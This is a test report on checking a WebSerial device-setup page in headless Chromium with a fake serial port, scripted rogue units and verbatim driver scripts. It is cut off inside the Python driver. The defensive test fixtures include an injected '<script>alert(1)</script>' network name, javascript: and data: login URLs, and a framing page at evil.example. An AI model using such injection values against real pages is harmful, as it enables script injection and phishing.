# The USB setup page in headless Chromium over a fake `navigator.serial` (plan #613, item page-browser)

`web/index.html` is the WebSerial setup page (published at
<https://signal-slot.github.io/tailvision/>). It talks JSON lines to the
unit's USB setup console, `src/setup_console.rs`. This run drives the page in
headless Chromium. An init script replaces `navigator.serial`. The bytes of
the fake port go either to the **real setup console** of the host-built
binary over a pty (the "bridge" cases, B*) or to a **scripted rogue unit** (the
R* cases). R* covers what the bridge cannot produce on a host, plus the
hardening checks F6, F8 and F9.

Result: **46 of 46 cases pass** on the fixed page. On the page as it was at
1dad2ef, **6 cases fail**. They come from four bugs, all fixed in
`web/index.html` (§5).

## 1. Scope: what ran, and what did not

Ran (host only, 2026-12-29):

- Headless Chromium (Playwright's `chromium-headless-shell`) loaded the page
  from the working tree. Playwright served it under its real URL
  `https://signal-slot.github.io/tailvision/` through `context.route`. Nothing
  was fetched from GitHub Pages, and nothing was pushed or redeployed.
- The real setup console served the pty: `setup_console::serve_path`, reached
  through the ignored test `setup_console::tests::serve_on_external_pty` (the
  pty-seam). The fakes were first on `PATH`, and the state lived in `$TMPDIR`.
- Scripted units covered the cases the bridge cannot produce: the Tailscale
  login link, the tailnet "Running" state, the `mcp_add` command, rogue
  replies, bad JSON and timeouts.

Not run, and why:

- **The login link and the `mcp add` command never come from the real
  console on a host.** Under `cfg(test)`, `tailscale::cli()` runs a stub
  path, never `tailscale` from `PATH`. So the console reports Tailscale as
  `unavailable`, and `login` errors (B9). The real binary cannot serve the
  console on a host either. `main.rs` starts `setup_console::run` only when a
  USB gadget was set up (`gadget.is_some()`), and only on `/dev/ttyGS0`. The
  steps after the login are therefore covered by scripted units (R1–R5, R9).
  The real exchange is covered by item board-01 on tailvision-01, which reads
  `login` and the mcp command from a unit that is already logged in.
- **Wi-Fi went through the NetworkManager backend, not wpa_supplicant.** A
  fake `nmcli` is on `PATH`, so `netmgr::nm()` picks the NM path. The wpa
  path reads `/sys/class/net/wlan0` before it ever calls `wpa_cli`, and the
  console's `test_app` has no `--wifi-iface` override. On a host without
  `wlan0`, Wi-Fi would only ever read `missing`. Fake `wpa_cli`,
  `wpa_supplicant` and `tailscale` are on `PATH` too, but they are never
  reached (each one logs and exits 1). The console's JSON replies are the
  same whichever backend runs. Join/scan errors differ only in their text.
- **The fake SerialPort only models Chrome's real port.** Its rules come
  from Chrome's WebSerial behaviour and the documented close recipe: `close()`
  rejects while a stream is locked, `open()` rejects on an open port, and a
  lost device errors the readable and fires `disconnect`. They were not
  checked against a real USB CDC ACM device in a browser with a display.
  Headless Chromium on this host does have a native `navigator.serial`
  (R21), but it has no port to open.
- The guided terminal flow and cargo-mutants belong to item
  setup-console-e2e. The Pi path is not part of this item.

## 2. Environment and commands

| | |
|---|---|
| Host | Ubuntu 24.04.5 LTS, x86_64 (connected task machine) |
| Playwright (Python) | **1.66.1** (`pip install playwright` in a venv) |
| Chromium | **161.0.8219.4**: Playwright's `chromium-headless-shell` v1260 (`browser.version`) |
| Python | 3.12.3 |
| tailvision | working tree at 1dad2ef plus this item's `web/index.html` changes; `cargo build` / `cargo test --no-run` (debug) |

The recipe of `docs/setup-page-browser-check.md` §2.2 (Chromium only):

```bash
mkdir -p "$CONNECTED_DEPS_DIR/playwright" && cd "$CONNECTED_DEPS_DIR/playwright"
python3 -m venv venv && ./venv/bin/pip install --quiet playwright
PLAYWRIGHT_BROWSERS_PATH="$CONNECTED_DEPS_DIR/playwright/browsers" ./venv/bin/playwright install chromium
# the image lacked libatk, libatk-bridge, libXcomposite, libXdamage, libXfixes,
# libXrandr, libgbm, libasound, libatspi (ldd on chrome-headless-shell):
sudo -n apt-get install -y libxcomposite1 libxdamage1 libxfixes3 libxrandr2 libasound2t64 \
  libatk1.0-0t64 libatk-bridge2.0-0t64 libatspi2.0-0t64 libgbm1 libxcb-shm0 libxcursor1 \
  libgtk-3-0t64 libpangocairo-1.0-0 libpango-1.0-0 libcairo-gobject2 libcairo2 libgdk-pixbuf-2.0-0
```

Build and run (the drivers live in `$TMPDIR/tv-page/` and are quoted in §6):

```bash
cd <repo> && cargo build && cargo test --no-run
# the unit-test binary of the tailvision bin target:
TV_TEST_BIN=$(cargo test --bin tailvision --no-run --message-format=json 2>/dev/null \
  | python3 -c 'import sys,json
for l in sys.stdin:
    m=json.loads(l)
    if m.get("reason")=="compiler-artifact" and m.get("executable") and m["target"]["kind"]==["bin"]: print(m["executable"])')
export TV_TEST_BIN PLAYWRIGHT_BROWSERS_PATH="$CONNECTED_DEPS_DIR/playwright/browsers"
"$CONNECTED_DEPS_DIR/playwright/venv/bin/python" -I "$TMPDIR/tv-page/drive.py" .        # the fixed page
"$CONNECTED_DEPS_DIR/playwright/venv/bin/python" -I "$TMPDIR/tv-page/drive.py" "$TMPDIR/before"
#   ^ $TMPDIR/before/web/index.html = `git show 1dad2ef:web/index.html`, the page before the fixes
```

`drive.py <repo> [filter]` serves `<repo>/web/index.html`. A filter runs
only the case groups whose function name contains it, for example
`rogue_f9`.

## 3. How the bridge works

```
 headless Chromium                         drive.py (asyncio)                 console.sh
 ┌──────────────────────────┐   binding   ┌────────────────────┐  pty master ┌────────────────────────────┐
 │ web/index.html           │ __fakeWrite │ per port id: unit  │────────────▶│ /dev/pts/N (slave, raw)    │
 │ navigator.serial = fake  │────────────▶│  Console → pty     │◀────────────│ tailvision unit-test bin   │
 │ (fake_serial.js, init    │◀────────────│  Rogue  → script   │ add_reader  │ serve_on_external_pty      │
 │  script)                 │ __fake.push │ queue → evaluate() │             │ PATH=fakes:…  TV_STATE=…   │
 └──────────────────────────┘  (base64)   └────────────────────┘             └────────────────────────────┘
```

- **Fake port** (`fake_serial.js`, added with `context.add_init_script`, so
  it runs before the page and outside its CSP). `navigator.serial` becomes an
  `EventTarget` whose `requestPort` records the filters and returns the port
  that `__fake.picker` names. `null` makes it throw `NotFoundError`, as a
  cancelled picker does. Each port has a real `ReadableStream` and
  `WritableStream`, so locking behaves as in the browser. A write goes to the
  Playwright binding `__fakeWrite(portId, base64)`. `__fake.push` enqueues the
  unit's bytes. `__fake.unplug`, `__fake.end` and `__fake.readError`
  simulate a lost device (NetworkError plus `disconnect` with `target` = the
  port), the port closing from the unit's side, and a non-fatal BreakError.
  The fake follows Chrome's rules for `close()` with locked streams and for
  `open()` on an open port. Bug P1 depends on these rules.
- **Bridge** (`drive.py` `Console`). Python opens a pty with `pty.openpty()`
  and keeps both ends open. `console.sh` starts the unit-test binary with
  `TV_SETUP_TTY=<slave>` and a clean environment: the fakes first on `PATH`,
  `TV_STATE` pointing at a fresh state directory in `$TMPDIR`, and
  `TAILVISION_NETMGR_SHIM_DNS_CONF` pointing into that directory, so that
  `write_local_dns` never touches `/etc`. Python waits until the slave is
  raw (ECHO and ICANON cleared), as the pty-seam notes ask. Then
  `loop.add_reader` relays the master's output, in order, through one queue
  to `page.evaluate('__fake.push(...)')`. The page's writes go back with
  `os.write(master, …)`. Every bridge case group gets a new console and a new
  state directory. The `nonet` mode (B13) runs the same console with
  `sudo -n unshare -n` in an empty network namespace, dropped back to this
  uid with `setpriv`. There `internet_reachable()` (a TCP connect to
  `login.tailscale.com:443`) fails, so a successful join answers
  `"internet": false`.
- **Fakes** (`fakes/`). `nmcli` serves scan, status and connection add/up
  from state files. A PSK of `wrong-password` makes `con up` fail the way NM
  does ("Secrets were required, but not provided"). A successful `con up`
  writes `wlan0:wifi:connected:<ssid>`. `hostname` and `hostnamectl` read and
  write `state/hostname`. Every call is appended to `state/argv.log`, which
  the cases check (rescan count, `hostnamectl set-hostname tv-desk`). No
  fixture has an IP address. The scan fixture includes `<script>…`,
  `Tom & Jerry <b>"x"</b>`, an escaped colon, a duplicate SSID and a hidden
  one.
- **Rogue units** (`drive.py` `Rogue`). The Python handler gets each request
  object and returns the raw lines to send back, or nothing (silence). Every
  request is recorded, so the cases can check ids and the `psk` sent.
- **Network.** `context.route('**/*')` answers the page URL with the file
  under test, answers `https://login.tailscale.com/*` with a stub, answers
  `https://evil.example/` with a framing page (R19), and **aborts everything
  else**. Every request is recorded. R22 shows that the page loads nothing
  but itself. Timeout cases install Playwright's fake clock
  (`page.clock.install()`) and step it with `run_for`, so 90 s timeouts take
  well under a second.
- **CSP.** The init script records every `securitypolicyviolation`. The
  harness also collects console messages that mention "Content Security
  Policy" or "Refused to". This covers the main page and every popup of
  every case (R23).

## 4. Results per step

The run on the fixed page (`run-after.log`, verbatim):

```text
chromium 161.0.8219.4
PASS  B1 connect (fake picker, real console)  status answered by the real console; picker filter 1d6b:0104, 115200 baud
PASS  B2 scan (auto on connect)  auto scan on connect: 6 networks deduped, strongest first; markup SSIDs shown as text; open net tagged
PASS  B3 rescan  Scan again runs one more nmcli dev wifi list
PASS  B4 masked PSK field  #psk is type=password, autocomplete=new-password; SSID row hidden for a listed net
PASS  B5 join: console rejects a 5-char password (error reply)  a Wi-Fi password is 8 to 63 characters
PASS  B6 join: wrong password (F8: #psk empty after)  could not join "HomeNet": nmcli con failed: simulation: Connection activation failed: Secrets were required, but not provided.
PASS  B7 join: success with Internet  joined (internet: true), step 4 enabled, #psk empty; Enter in #psk submits
PASS  B8 name: rename and invalid name (error reply)  invalid → "a name is 1 to 63 letters, digits and hyphens, not starting or ending with a hyphen"; valid → "Renamed to tv-desk.", hostnamectl ran
PASS  B9 login over the bridge (Tailscale unavailable under cfg(test))  console error shown ("spawn tailscale: No such file or directory (os error 2)"), blank tab closed
PASS  B10 join: Other network (typed SSID)  "Other network…" with a typed SSID joins it
PASS  B11 unplug (disconnect event) and replug  "The USB connection was lost. Plug the unit in again and press Connect."; replug + Connect → "Connected to tv-desk."
PASS  B12 scan fails (error reply)  nmcli -t failed: simulation: Wi-Fi scan failed
PASS  B13 join: no Internet (real console, empty netns)  open network joined in an empty netns → "Connected, but this network does not reach the Internet. Tailscale needs it: pick another network."
PASS  R1 login link opens, poll, Done shows the mcp add command  tab → https://login.tailscale.com/a/abc123 (opener null); poll → Running; mcp add shown; polling stopped
PASS  R2 Copy puts the mcp add command on the clipboard  clipboard = "claude mcp add --transport http tvrogue http://tvrogue/mcp"; label back to Copy after 1.5 s
PASS  R3 "Open the Tailscale page again"  reopen opens the same https link with noopener
PASS  R4 blank tab is written under the CSP, then gets the link  tab text "Getting the Tailscale page fro…", font '16px system-ui', then navigated to the link; no CSP error
PASS  R5 F6 rogue login link: javascript: URL  refused: "The unit sent a login link that is not a Tailscale page, so it was not opened."; blank tab closed; nothing loaded
PASS  R5 F6 rogue login link: another host  refused: "The unit sent a login link that is not a Tailscale page, so it was not opened."; blank tab closed; nothing loaded
PASS  R5 F6 rogue login link: http (not https)  refused: "The unit sent a login link that is not a Tailscale page, so it was not opened."; blank tab closed; nothing loaded
PASS  R5 F6 rogue login link: lookalike host  refused: "The unit sent a login link that is not a Tailscale page, so it was not opened."; blank tab closed; nothing loaded
PASS  R5 F6 rogue login link: credentials in URL  refused: "The unit sent a login link that is not a Tailscale page, so it was not opened."; blank tab closed; nothing loaded
PASS  R5 F6 rogue login link: data: URL  refused: "The unit sent a login link that is not a Tailscale page, so it was not opened."; blank tab closed; nothing loaded
PASS  R6 F8 #psk empty after a failed join  error reply → #psk empty
PASS  R7 F8 #psk empty after a join without Internet  "internet": false → #psk empty
PASS  R8 F8 #psk empty after a join that times out  no answer for 90 s → "The unit did not answer in time. Is it still plugged in?", #psk empty, Join enabled
PASS  R9 F9 rogue mcp_add: shell metacharacters  not shown ("The unit sent an unexpected command, so it is not shown."); Copy puts '' on the clipboard
PASS  R9 F9 rogue mcp_add: newline  not shown ("The unit sent an unexpected command, so it is not shown."); Copy puts '' on the clipboard
PASS  R9 F9 rogue mcp_add: command substitution  not shown ("The unit sent an unexpected command, so it is not shown."); Copy puts '' on the clipboard
PASS  R9 F9 rogue mcp_add: other program  not shown ("The unit sent an unexpected command, so it is not shown."); Copy puts '' on the clipboard
PASS  R9 F9 rogue mcp_add: https/other path  not shown ("The unit sent an unexpected command, so it is not shown."); Copy puts '' on the clipboard
PASS  R10 bad JSON / stray lines before the answer  bad JSON, a non-JSON line and an unknown id are skipped; the real answer is used
PASS  R11 only bad JSON → no answer (timeout)  5 status tries × 3 s, then "The unit does not answer. Is it still starting up? Wait a moment and press Connect again."
PASS  R12 timeout, then Connect again (same port)  "press Connect again" on the same port connects
PASS  R13 error replies (scan, hostname)  scan → "scan: wlan0 is busy"; hostname → "hostnamectl failed: denied"
PASS  R14 line over 64 KiB without newline (buffer cap)  a 70 000-byte line without newline is dropped ("overlong line"), next answer used
PASS  R15 port closed by the unit (stream ends), then Connect again  "The USB connection was lost. Plug the unit in again and press Connect."; Connect again (same port) → "Connected to tvrogue."
PASS  R16 non-fatal read error (BreakError), then Connect again  "The USB connection was lost. Plug the unit in again and press Connect."; Connect again (same port) → "Connected to tvrogue."
PASS  R17 cable pulled while a join waits  pending join ends at once: "The USB connection was lost. Plug the unit in again and press Connect.", Join enabled, #psk empty
PASS  R24 cable pulled while Connect waits for the first answer  message stays "The USB connection was lost. Plug the unit in again and press Connect." after the 15 s of status tries
PASS  R18 port picker cancelled / open fails  picker cancelled → no message; open fails → "Failed to open serial port."; then connects
PASS  R19 frame-buster  framed at another origin → body hidden (display none), no elements left, only the whitespace parsed after the script ('\n\n\n')
PASS  R20 Japanese locale  tvrogue に接続しました。
PASS  R21 no WebSerial (info)  headless shell without the fake: 'serial' in navigator = True; html class=''; unsupported note visible=False
PASS  R22 initial state, no subresource requests  only step 1 active; the page loads nothing but itself
PASS  R23 CSP: no violation or console CSP error in any case above  none seen
46 passed, 0 failed
```

The run on the page as it was at 1dad2ef, with the same drivers. Only the
failures are shown; the other 40 cases pass:

```text
chromium 161.0.8219.4
FAIL  R8 F8 #psk empty after a join that times out  AssertionError: #wifi-msg: 'timeout' !~ 'did not answer in time'
FAIL  R12 timeout, then Connect again (same port)  AssertionError: The port is already open.
FAIL  R15 port closed by the unit (stream ends), then Connect again  AssertionError: The port is already open.
FAIL  R16 non-fatal read error (BreakError), then Connect again  AssertionError: The port is already open.
FAIL  R17 cable pulled while a join waits  AssertionError: still "Joining HomeNet… (up to a minute)" spinning=True, Join disabled=True
FAIL  R24 cable pulled while Connect waits for the first answer  AssertionError: The unit does not answer. Is it still starting up? Wait a moment and press Connect again.
40 passed, 6 failed
```

The steps of the item, mapped to the cases:

| Step | Cases | Result |
|---|---|---|
| connect (port picker faked) | B1, R18 (picker cancelled / open fails), R22 (initial state) | PASS |
| name / rename (+ invalid name, error reply) | B8, R13 | PASS |
| scan, rescan, scan error | B2, B3, B12, R13 | PASS |
| join: success / wrong password / no Internet / Other network / bad password length | B7 / B6 / B13, R7 / B10 / B5 | PASS |
| masked PSK | B4 (`type=password`, `autocomplete=new-password`) | PASS |
| login link | R1, R3, R4 (blank tab under the CSP); B9 (real console: Tailscale unavailable, error shown, tab closed) | PASS |
| mcp add command shown and Copy | R1, R2 | PASS |
| port closed / unplugged | B11 (disconnect + replug), R15 (stream ends), R16 (read error), R17 (pending join), R24 (during Connect) | PASS after fix (R15–R17, R24 failed before) |
| timeout | R8 (join, 90 s), R11 (Connect: 5 × 3 s), R12 (Connect again after no answer) | PASS after fix (R12 failed; R8's message was the bare word "timeout") |
| bad JSON | R10 (stray lines before the answer), R11 (only bad JSON) | PASS |
| error replies | B5, B6, B8, B9, B12, R13 | PASS |
| F6: rogue login URL refused | R5 × 6 (`javascript:`, other host, `http:`, lookalike host, credentials, `data:`) | PASS |
| F8: `#psk` empty after a failed join | B6 (real console), R6 (error reply), R7 (no Internet), R8 (timeout), R17 (unplug) | PASS |
| F9: malicious `mcp_add` neither shown nor copied | R9 × 5 (`;`, newline, `$(…)`, another program, path traversal) | PASS |
| CSP blocks nothing the page needs | R23 (no violation, no console CSP error in any case or popup), R4 (CSSOM writes to the blank tab) | PASS |
| also: frame-buster, Japanese, no WebSerial, buffer cap | R19, R20, R21 (info), R14 | PASS |

## 5. Bugs found and their fixes (`web/index.html`)

**P1: "Connect again" on the same port failed with "The port is already
open." (R12, R15, R16).** After "The unit does not answer… press Connect
again", the page kept the old port open, with its reader locked by the read
loop. Connect called `port.close()`, which Chrome rejects while a stream is
locked (the rejection was swallowed), and then `p.open()` on the same port,
which rejects with `InvalidStateError`. So the retry that the page itself
suggests could never succeed. Unplugging was the only way out. `lost()`
(port closed by the unit, or a non-fatal read error such as a BreakError)
had the same problem: it dropped the references without closing the port, so
Connect on the same port failed the same way.
*Fix.* The page keeps its reader and the `pipeTo` promise. A new `release()`
follows Chrome's documented order: cancel the reader, wait for the pipe,
release the writer's lock, then close the port. Connect waits for any
release still running, releases the old port, and only then opens. The read
loop calls `lost()` only for the port that is still current (`p === port`).
This replaces the `closing` flag, which raced with the read loop's
asynchronous end.

**P2: a request that was waiting when the cable was pulled hung until its
timeout (R17).** `lost()` left `pending` alone. A join stayed at "Joining
HomeNet… (up to a minute)" with its spinner and a disabled Join button for up
to 90 s, and then said "timeout". A login waited for up to 90 s. A late timer
could also overwrite messages after a reconnect.
*Fix.* `release()` settles every pending request at once with the "USB
connection was lost" error. `call()` without a writer fails the same way,
instead of with a `TypeError` about `null`.

**P3: the cable pulled during Connect's first status tries showed "does not
answer" over "connection lost" (R24).** The five status tries ran to the end
against a lost port, and then wrote the misleading "Is it still starting
up?" message.
*Fix.* The tries stop when the port is no longer the one they started on, and
the "lost" message stays.

**P4: a timed-out request showed the bare word "timeout" (R8 before the
fix).** *Fix.* There is a localized message, "The unit did not answer in
time. Is it still plugged in?" (ja: 本体から時間内に応答がありませんでした。つながっているか確かめてください。).

Also in the fix: `lost()` resets `scanned` and `choosing`. After a replug
onto a unit without Wi-Fi, the page then scans again instead of showing the
old list.

Both edits to the inline script came with a new `script-src` hash in the CSP
meta tag (`cargo test --test web_page_csp`). The style is unchanged, and so
is its hash.

Observed, and **not** bugs (no change):

- *Framed page.* It keeps whitespace text nodes (`'\n\n\n'`): the parser adds
  the text after `</script>` once the frame-buster has run. The body is
  `hidden` (`display: none`) and has no elements (R19).
- *Error replies from the console are shown verbatim*, in English, for
  example `could not join "HomeNet": nmcli con failed: simulation: …`. This
  is by design: the page has no translation for the unit's own errors.
- *Under `cfg(test)`, the real console's `login` answers
  `spawn tailscale: No such file or directory (os error 2)`* (the stub path,
  see §1). On a unit, the text is `tailscale`'s own.
- *Headless Chromium has a native `navigator.serial`* (R21), so the "needs
  Chrome or Edge" note stays hidden there, as it should.

## 6. The drivers, verbatim

They are kept in `$TMPDIR/tv-page/` and are not committed.

### `console.sh`

```bash
#!/bin/bash
# Serves the real setup console (src/setup_console.rs, host-built unit-test
# binary) on the pty slave $1, with the fakes first on PATH and state in $2.
# $3 = "nonet": run it in an empty network namespace (no route to the
# Internet, so a join answers "internet": false), dropped back to this uid.
set -eu
tty="$1"; state="$2"; mode="${3:-net}"
here="$(cd "$(dirname "$0")" && pwd)"
: "${TV_TEST_BIN:?path of the tailvision unit-test binary}"
envs=(env -i "HOME=$HOME" "TMPDIR=$TMPDIR" "TV_STATE=$state" "TV_SETUP_TTY=$tty"
      "TAILVISION_NETMGR_SHIM_DNS_CONF=$state/dns.conf" "RUST_LOG=info"
      "PATH=$here/fakes:/usr/local/bin:/usr/bin:/bin")
cmd=("$TV_TEST_BIN" setup_console::tests::serve_on_external_pty --exact --ignored --nocapture)
if [ "$mode" = nonet ]; then
  exec sudo -n unshare -n /usr/bin/setpriv --reuid="$(id -u)" --regid="$(id -g)" --clear-groups \
    "${envs[@]}" "${cmd[@]}"
fi
exec "${envs[@]}" "${cmd[@]}"
```

### `fakes/nmcli`

```bash
#!/bin/bash
# fake nmcli for the setup-page bridge: state in $TV_STATE, argv to argv.log
S="${TV_STATE:?}"
echo "nmcli $*" >> "$S/argv.log"
args="$*"
fail() { echo "simulation: $1" >&2; exit 4; }
case "$args" in
  *"dev status"*)    cat "$S/dev-status" 2>/dev/null || echo "wlan0:wifi:disconnected:"; exit 0;;
  *"dev show"*)      exit 0;;   # no address: no IP literal in any fixture
  *"dev wifi list"*) [ -f "$S/fail-scan" ] && fail "Wi-Fi scan failed"; cat "$S/scan" 2>/dev/null; exit 0;;
  *"con show"*)      cat "$S/con-show" 2>/dev/null; exit 0;;
  *"con delete"*)    exit 0;;
  *"con add"*)
    ssid=""; prev=""; for a in "$@"; do [ "$prev" = "ssid" ] && ssid="$a"; prev="$a"; done
    printf '%s' "$ssid" > "$S/adding"
    case "$args" in *wrong-password*) touch "$S/bad-secret";; *) rm -f "$S/bad-secret";; esac
    exit 0;;
  *"con up"*)
    sleep 0.3
    [ -f "$S/bad-secret" ] && fail "Connection activation failed: Secrets were required, but not provided."
    ssid=$(cat "$S/adding" 2>/dev/null)
    printf 'wlan0:wifi:connected:%s\n' "${ssid//:/\\:}" > "$S/dev-status"
    exit 0;;
esac
exit 0
```

### `fakes/hostname` and `fakes/hostnamectl`

```bash
#!/bin/bash
S="${TV_STATE:?}"; echo "hostname $*" >> "$S/argv.log"
cat "$S/hostname" 2>/dev/null || echo tvtest
```

```bash
#!/bin/bash
S="${TV_STATE:?}"; echo "hostnamectl $*" >> "$S/argv.log"
[ "$1" = set-hostname ] && [ -n "$2" ] && printf '%s\n' "$2" > "$S/hostname"
exit 0
```

The other fakes (`wpa_cli`, `wpa_supplicant`, `tailscale`, `busctl`,
`rfkill`, `iw`, `raspi-config`, `udhcpc`) are the same 3-line stub. None of
them was called in this run:

```bash
#!/bin/bash
echo "wpa_cli $*" >> "${TV_STATE:?}/argv.log"
exit 1
```

### `fake_serial.js`

```js
// Fake WebSerial for web/index.html, injected with page.add_init_script.
// Bytes the page writes go to window.__fakeWrite(portId, base64) (a
// Playwright binding: the Python driver relays them to the pty, or to a
// scripted rogue unit). The driver pushes the unit's bytes back with
// __fake.push(portId, base64). Models Chrome's SerialPort rules that matter
// to the page: open() on an open port rejects InvalidStateError; close()
// rejects while its readable or writable is locked; a lost device errors the
// readable with NetworkError and fires 'disconnect' (target = the port) at
// the port and at navigator.serial.
(() => {
  const F = window.__fake = {
    ports: {}, picker: 'p1', filters: null, opens: [], closes: [], violations: [], openError: null,
  };
  document.addEventListener('securitypolicyviolation',
    e => F.violations.push(`${e.violatedDirective} ${e.blockedURI} ${e.sourceFile}:${e.lineNumber}`));
  const serial = new EventTarget();
  class FakePort extends EventTarget {
    constructor(id) { super(); this.id = id; this.isOpen = false; this.gone = false; this.readable = null; this.writable = null; this._c = null; }
    getInfo() { return { usbVendorId: 0x1d6b, usbProductId: 0x0104 }; }
    async open(o) {
      if (this.gone) throw new DOMException('The device has been lost.', 'NetworkError');
      if (this.isOpen) throw new DOMException('The port is already open.', 'InvalidStateError');
      if (F.openError) throw new DOMException(F.openError, 'NetworkError');
      this.isOpen = true; F.opens.push({ id: this.id, baudRate: o && o.baudRate });
      const self = this;
      this.readable = new ReadableStream({ start(c) { self._c = c; }, cancel() { self._c = null; } });
      this.writable = new WritableStream({
        async write(chunk) {
          if (!self.isOpen || self.gone) throw new DOMException('The device has been lost.', 'NetworkError');
          let s = ''; for (const b of chunk) s += String.fromCharCode(b);
          await window.__fakeWrite(self.id, btoa(s));
        },
      });
    }
    async close() {
      if (!this.isOpen) throw new DOMException('The port is already closed.', 'InvalidStateError');
      if (this.readable && this.readable.locked) throw new TypeError("Failed to execute 'close' on 'SerialPort': Cannot cancel a locked stream");
      if (this.writable && this.writable.locked) throw new TypeError("Failed to execute 'close' on 'SerialPort': Cannot abort a locked stream");
      this.isOpen = false; this.readable = null; this.writable = null; this._c = null; F.closes.push(this.id);
    }
  }
  const port = id => (F.ports[id] = F.ports[id] || new FakePort(id));
  F.port = port;
  F.push = (id, b64) => {
    const p = F.ports[id]; if (!p || !p._c) return false;
    const s = atob(b64); const u = new Uint8Array(s.length);
    for (let i = 0; i < s.length; i++) u[i] = s.charCodeAt(i);
    try { p._c.enqueue(u); return true; } catch { return false; }
  };
  // The unit's side ends the stream (port closed under the page).
  F.end = id => { const p = F.ports[id]; if (p && p._c) { try { p._c.close(); } catch {} p._c = null; } };
  // A non-fatal read error (Chrome: BreakError, FramingError, ...): the
  // port stays open.
  F.readError = id => { const p = F.ports[id]; if (p && p._c) { try { p._c.error(new DOMException('Break received', 'BreakError')); } catch {} p._c = null; } };
  F.unplug = id => {
    const p = F.ports[id]; if (!p) return;
    p.gone = true;
    if (p._c) { try { p._c.error(new DOMException('The device has been lost.', 'NetworkError')); } catch {} p._c = null; }
    p.dispatchEvent(new Event('disconnect'));
    const e = new Event('disconnect'); Object.defineProperty(e, 'target', { get: () => p });
    serial.dispatchEvent(e);
  };
  serial.requestPort = async (o) => {
    F.filters = o && o.filters;
    if (F.picker === null) throw new DOMException('No port selected by the user.', 'NotFoundError');
    return port(F.picker);
  };
  serial.getPorts = async () => Object.values(F.ports).filter(p => !p.gone);
  Object.defineProperty(Navigator.prototype, 'serial', { get: () => serial, configurable: true });
})();
```

### `drive.py`

```python
#!/usr/bin/env python3
"""Drives web/index.html in headless Chromium over a fake navigator.serial.

Bridge cases: each port's bytes go to a pty whose other end is served by the
real setup console (setup_console::tests::serve_on_external_pty in the
host-built unit-test binary, see console.sh). Rogue cases: a scripted unit in
this file answers instead. Usage:

  TV_TEST_BIN=<unit-test binary> drive.py <repo> [case-filter]
"""
import asyncio, base64, json, os, pty, re, signal, subprocess, sys, termios, time, tty
from pathlib import Path
from playwright.async_api import async_playwright

REPO = Path(sys.argv[1]).resolve()
FILTER = sys.argv[2] if len(sys.argv) > 2 else ''
HERE = Path(__file__).resolve().parent
PAGE_URL = 'https://signal-slot.github.io/tailvision/'
RESULTS = []
CSP_SEEN = []
SCAN = '\n'.join([
    'HomeNet:82:WPA2', 'HomeNet:40:WPA2', 'CafeOpen:55:--', '<script>alert(1)</script>:61:WPA2',
    'Tom & Jerry <b>"x"</b>:30:WPA1 WPA2', 'it\\:s a trap:20:WPA2', ':70:WPA2', 'Lab-5G:90:WPA3',
]) + '\n'


def record(case, ok, detail=''):
    RESULTS.append((case, 'PASS' if ok else 'FAIL', detail))
    print(f"{'PASS' if ok else 'FAIL'}  {case}  {detail}", flush=True)


# ------------------------------------------------------------------ units
class Console:
    """The real console on a pty: python keeps both ends open."""

    def __init__(self, mode='net'):
        self.mode = mode
        self.master, self.slave = pty.openpty()
        self.path = os.ttyname(self.slave)
        self.state = Path(os.environ['TMPDIR']) / f'tv-page-state-{os.getpid()}-{time.monotonic_ns()}'
        self.state.mkdir()
        (self.state / 'scan').write_text(SCAN)
        (self.state / 'hostname').write_text('tvtest\n')
        self.log = open(self.state / 'console.log', 'w')
        self.proc = subprocess.Popen([str(HERE / 'console.sh'), self.path, str(self.state), mode],
                                     stdout=self.log, stderr=subprocess.STDOUT, start_new_session=True)
        deadline = time.time() + 30
        while True:
            lflag = termios.tcgetattr(self.slave)[3]
            if lflag & (termios.ECHO | termios.ICANON) == 0:
                break
            if time.time() > deadline or self.proc.poll() is not None:
                raise RuntimeError(f'console never opened {self.path}: {(self.state / "console.log").read_text()}')
            time.sleep(0.05)
        self.to_page = None

    def attach(self, loop, push):
        def readable():
            try:
                data = os.read(self.master, 65536)
            except OSError:
                return
            push(data)
        loop.add_reader(self.master, readable)

    def write(self, data):
        os.write(self.master, data)

    def argv(self):
        p = self.state / 'argv.log'
        return p.read_text() if p.exists() else ''

    def close(self, loop):
        if self.master is None:
            return
        loop.remove_reader(self.master)
        # The console runs as this uid (also under sudo unshare): find it by
        # its TV_SETUP_TTY.
        mark = f'TV_SETUP_TTY={self.path}'.encode()
        for pid in os.listdir('/proc'):
            if not pid.isdigit():
                continue
            try:
                env = Path(f'/proc/{pid}/environ').read_bytes().split(b'\0')
            except OSError:
                continue
            if mark in env:
                try:
                    os.kill(int(pid), signal.SIGKILL)
                except OSError:
                    pass
        try:
            self.proc.wait(timeout=10)
        except subprocess.TimeoutExpired:
            pass
        os.close(self.master)
        os.close(self.slave)
        self.master = None
        self.log.close()


def state(**kw):
    s = {'product': 'tailvision', 'version': '0.1.0', 'hostname': 'tvrogue',
         'wifi': {'state': 'connected', 'ssid': 'HomeNet', 'ip': None, 'hotspot': False},
         'tailscale': {'state': 'NeedsLogin', 'running': False, 'dns_name': None, 'ip': None},
         'login': {'url': None, 'waiting': False, 'error': None}, 'mcp_add': None}
    for k, v in kw.items():
        if isinstance(v, dict):
            s[k] = {**s[k], **v}
        else:
            s[k] = v
    return s


class Rogue:
    """A scripted unit: handler(req) -> list of raw lines (or bytes)."""

    def __init__(self, handler=None):
        self.handler = handler or (lambda r: [ok(r, state=state())])
        self.buf = b''
        self.reqs = []
        self.push = None

    def attach(self, loop, push):
        self.push = push

    def write(self, data):
        self.buf += data
        while b'\n' in self.buf:
            line, self.buf = self.buf.split(b'\n', 1)
            req = json.loads(line)
            self.reqs.append(req)
            for out in self.handler(req) or []:
                self.push(out if isinstance(out, bytes) else (out + '\r\n').encode())

    def close(self, loop):
        pass


def ok(req, **kw):
    return json.dumps({'ok': True, 'id': req['id'], **kw})


def err(req, e):
    return json.dumps({'ok': False, 'id': req['id'], 'error': e})


# ------------------------------------------------------------------ harness
class Harness:
    def __init__(self, browser, locale='en-US', clock=False):
        self.browser, self.locale, self.clock = browser, locale, clock
        self.units = {}
        self.console_msgs = []
        self.popups = []
        self.requests = []

    async def __aenter__(self):
        self.loop = asyncio.get_running_loop()
        self.ctx = await self.browser.new_context(locale=self.locale)
        await self.ctx.grant_permissions(['clipboard-read', 'clipboard-write'], origin='https://signal-slot.github.io')
        html = (REPO / 'web/index.html').read_bytes()

        async def route(r):
            u = r.request.url
            self.requests.append(u)
            if u == PAGE_URL:
                await r.fulfill(status=200, content_type='text/html; charset=utf-8', body=html)
            elif u.startswith('https://login.tailscale.com/'):
